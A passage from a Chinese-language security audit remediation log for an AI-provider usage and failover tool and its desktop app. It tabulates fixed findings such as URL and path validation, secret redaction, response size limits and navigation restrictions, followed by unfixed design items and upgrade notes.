| F-M3 | ✅（可控） | 新增公开配置 `failoverAllowedProviders`（默认 `[]` = 全部），在固定链/自动链/粘性路由/发现路由处统一过滤，未知 id 丢弃。**2026-12-04 追修**：白名单条目可写用量 id（`glm`/`opencode-go`/`command-code`）或该订阅的模型线路（`zai`/`zai-coding-cn`/`bigmodel`），`providerAllowed` 用 `usageIdFor` 比对订阅身份；`normalizeAllowedProviders` 增加 `aliases` 参数，第二次归一化（`failoverConfig()` 带 `knownProviders`）不再把模型线路 id 清空——修复前 `failoverAllowedProviders: ["zai-coding-cn"]` 会被清成 `[]`，白名单失效为“放行全部”，与 F-M3 的初衷相反。回归用例：`test/failover-route.test.mjs` 走真实 `boot()`/`readConfig` 链路。跨厂商转发完整对话仍是产品的既定行为，但现可按厂商白名单关闭。 | `normalizeAllowedProviders`、`providerAllowed`、`usageIdFor`；[lib/index.js](../lib/index.js) Config schema 与 `readConfig`；`test/failover-route.test.mjs` |
| F-M4 | ✅ | 失败归因改为 **失败对象身份比较**（`seenFailures` WeakSet + 请求 signal WeakMap），`await next()` 前捕获 failure/signal；删除 2 s 时间窗。 | `recordRequestFailure`、`onRequestError`、`rememberTerminalFailure` |
| F-M5 | ✅ | AUTH 冷却默认 **30 分钟**、上限 1 小时；冷却/候选相关配置签名变化时自动解除 AUTH 封锁（配额封锁保留）。 | `FAILOVER_DEFAULTS.authCooldownMs`、`MAX_AUTH_COOLDOWN_MS`、`forgetAuthBlocks` |
| P-M1 | ✅ | `toIso` 非法/越界时间 → `null`（不抛）；Command Code 滚动窗口循环逐窗口 try/catch。 | [lib/providers.js](../lib/providers.js) `isoFromMs`/`toIso`、`readCommandCode` |
| P-M2 | ✅ | 辅助 console 用量请求 **3 s 预算**（`settleWithin` + AbortController），超时记 `opencodeUsage.ok:false`，不阻塞配额结果；宿主侧 `startProviderRead` 另有 20 s 总超时。 | `USAGE_READ_BUDGET_MS`；[lib/index.js](../lib/index.js) `startProviderRead` |
| D-M1 | ✅ | `*BaseUrl` 强制 https（回环允许 http），拒 userinfo/query/hash；`*ApiKeyEnv` 限定 `[A-Za-z_][A-Za-z0-9_]*`；`*AuthFile/*DbFile` 必须是绝对或 `~/` 路径；上游错误不再回显 body。 | [desktop/lib/config.mjs](../desktop/lib/config.mjs) `isValidBaseUrl`/`isValidApiKeyEnvName`/`isValidFilePath` |
| S-M1 | ✅ | 所有导航类型与子框架只允许 `about:` 与 **127.0.0.1/localhost + 预期端口**，其余一律取消并用系统浏览器打开外部链接。 | `decidePolicyFor` 导航策略 |
| S-M2 | ✅ | `serverPath` 必须 realpath 后位于 app bundle 或已登记 packageDir、常规文件、`mode & 0o022 == 0`、属主本人或 root；`nodePath` 同样校验且限定系统前缀。 | `trustedFileInfo`、`isTrustedExecutable`、`resolveLaunchPlan` |
| S-M3 | ✅ | 日志 `open(O_NOFOLLOW)` + `fstat` 常规文件校验 + **5 MB 轮转**；`DSH_PROVIDER_USAGE_HOME` 相对路径含 `..` 或 `\\` 时回退默认。 | `appendLog`、`desktopDirectory()` |

### 低危

| 编号 | 状态 | 修复要点 |
| --- | --- | --- |
| F-L1 | ✅ | 封锁 `until` 封顶 7 天（写入与恢复两处）。 |
| F-L2 | ✅ | 配额快照 `reset` 可缩短退避估计（显式 retry-after / AUTH 下限与 7 天上限保留）。 |
| F-L3 | ✅ | health `code` 截断 80 字符；`message` 脱敏 Bearer / `sk-` / `key=` 等（`redactSecrets`），落盘与 `getStatus` 同源。 |
| F-L4 | ✅ | health-store `save()`：`wx` 建 temp → write → fsync → rename，失败清理 temp。 |
| F-L5 | ✅ | 删除无效配置 `requireEmptyAttempt`；`attemptIsEmpty` 保留为 legacy helper 并注明。 |
| F-L6 | ✅ | fallback 以非 `onCodes` 失败且无可见输出时，向用户展示 primary 的原始错误。 |
| F-L7 | ✅ | `claimProbe` 返回是否占有租约，abort/finish 时释放。 |
| P-L3 | ✅ | 所有上游响应体经 `readTextWithLimit`/`readJsonWithLimit`（2 MiB，流式超限即取消）。 |
| P-L4 | ✅ | `fetch` 一律 `redirect:"manual"`，3xx → `http-error`，不读 body。 |
| P-L5 | ✅ | `pickBaseUrl`：非法 `baseUrl` 丢弃并告警，回退 `entry.baseURL`/默认；GLM 非法 `glmBaseUrl` 忽略。宿主设置 POST 同样校验。 |
| P-L6 | ✅ | `consoleBaseUrl` 校验配置覆盖值与 grant 记录的 `metadata.server`，非法回退公共 console；错误只含 `summarizeErrorBody` 摘要。 |
| P-L7 | ✅ | GLM 仅在 **401/403/404** 才把 token 转发到 bigmodel；网络/超时/5xx/429/3xx/不可解析 2xx 直接停止。 |
| P-L8 | ✅ | `glmMonitorStamp` 固定 UTC+8 日历。 |
| P-L9 | ✅ | `sessionDiag().active` 检测 `globalThis.fetch` 是否仍为我们的 wrapper（`fetch-replaced`）；用量响应新增 `sessionHeader.installed` / `installReason`。 |
| P-L10 | ✅ | `sanitizeSessionId`：仅可打印 ASCII、1–128 字符、无首尾空白；非法时跳过 header 并计入 `diag.skipped`。 |
| D-L1 | ✅ | 请求体 `Buffer.concat` 后一次解码（多字节跨 chunk 测试覆盖）。 |
| D-L2 | ✅ | `/api/usage?refresh=1` 5 s 内退化为非强制；POST 仍需 `x-dsh-desktop` 与令牌。 |
| D-L3 | ✅ | `stop()`：2 s 兜底定时器 + 关闭全部连接（含 Node<18.2 回退逐 socket destroy）；Swift `stopServer` SIGTERM 3 s 后升级 SIGKILL。 |
| D-L4 | ✅ | `build --output` 拒绝 `/`、HOME 及其祖先、源码树、非 `.app`、已存在但非本包 bundle 的路径；plist 字段 XML 转义。 |
| D-L5 | ✅ | 非 loopback `--host` 打印 WARNING（API 仍受令牌保护）。 |
| S-L1 | ✅ | `open-url` 仅允许回环；脚本消息要求主框架 + 回环 origin + 预期端口。 |
| S-L2 | ✅ | 全局鼠标监听仅在调整尺寸期间安装，结束/重置时卸载。 |
| S-L3 | ✅ | 同 S-M3：5 MB 轮转、单次写入。 |
| S-L4 | ✅ | 解析 READY 行的 token 后先用 `URLSession` 带 Bearer 探测 `/api/health`，200 才加载页面；token 不写日志。 |
| S-L5 | ✅ | `webViewWebContentProcessDidTerminate` 重新加载并修正 `serverReady`。 |
| S-L7 | ✅ | 强制刷新排队，不再被在飞的非强制请求吞掉。 |
| S-L9 | ✅ | `panelMode`/`locale`/`providerOrder` 客户端白名单归一化后才转发 native bridge。 |
| C-L1 | ✅ | 新增 `normalizeFailover` 在 widget 与设置页过滤非对象元素；widget 外包本地 `WidgetBoundary`（class 组件，错误态显示重试；测试环境无 React.Component 时退化为原 widget）。 |
| C-L2 | ✅ | 翻译键白名单 `/^(window|balance)\.[a-z0-9-]+$/`；`fallbackT` 改 `Object.hasOwn`。 |
| C-L3 | ✅ | `formFromValue` 按默认值类型过滤（`providerOrder` 经 `providerOrderFromForm` 归一化）；启用判定改 `=== true`。 |
| C-L4 | ✅ | `setStamp((n) => n + 1)`；折叠状态在 updater 外持久化。 |
| C-L5 | ✅ | provider 头改为 `div.dpu-provider-row` = `button.dpu-provider-head`（名称/徽章/百分比）+ `div.dpu-provider-side`（余额链接/充值/增量），链接不再嵌在 `<button>` 内。 |
| C-L6 | ✅ | `copyText` 回退路径 try/finally 删除 textarea。 |
| I-L1 | ✅ | 更新检查失败 1 小时后重试（成功仍缓存 24 h），失败保留上次 `latest`。 |
| I-L2 | ✅ | `handleUsage` 仅 GET/HEAD（其余 405），错误文本截断 500。 |

### 信息级：已修 / 未修

- 已修：UA 去掉硬编码版本号；`which node` 只取首行并校验可执行位；`launchctl bootstrap/bootout` 在 app 自身进程内尽力执行（测试/CLI 不触发）；YAML `refs:` 只接受映射自身缩进层的键（嵌套子键不再被当作 ref）；`uninstall --purge` 拒绝 HOME 本身与根、按 pid 停进程；index.html 增加 meta CSP；`toggleFailover` 后通知 widget 刷新；`json.error` 与非空 providers 并存时同时展示；"Token:" 进入 i18n（`widget.tokens.metric`）；进度条宽度 NaN 防护；`formatMoney` 非字符串 currency 防护；刷新按钮补 `type="button"`；`process.exit(signal === "SIGTERM" ? 0 : 0)` 简化。
- 未修（有意保留，属设计或进程内信任边界）：`FAILOVER_INTERNAL` Symbol 可枚举（同进程其他插件本就可做任何事）；多进程共享 profile 目录；桌面 `credentials` 覆盖值明文存 `desktop.json`（0600/0700，与 DSH 自身存储一致）；`/api/health` 仍返回 pid/端口/版本（现需令牌）；设置 POST 不检查 content-type（同源围栏成立）；failover 5 s 状态轮询在隐藏标签页仍调度；`matchesBase` 大小写敏感前缀；`commandCodePlan` 前缀匹配。

### 行为变化（升级须知）

1. 桌面面板 API 现在需要每次启动生成的令牌；旧版 Swift 外壳配新版 server（或反之）无法工作，请同时重建 .app（`node desktop/build.mjs`）。
2. 自动更新需要 npm 与 npmmirror（或 GitHub）至少两源一致且有 registry integrity；仅镜像先发布的版本会被暂缓并提示 `unconfirmed`。
3. AUTH 类失败冷却从 24 小时降为 30 分钟（上限 1 小时）。
4. 新增设置项 `failoverAllowedProviders`；移除无效项 `failoverRequireEmptyAttempt`。
5. 桌面"在浏览器中打开"菜单已移除。
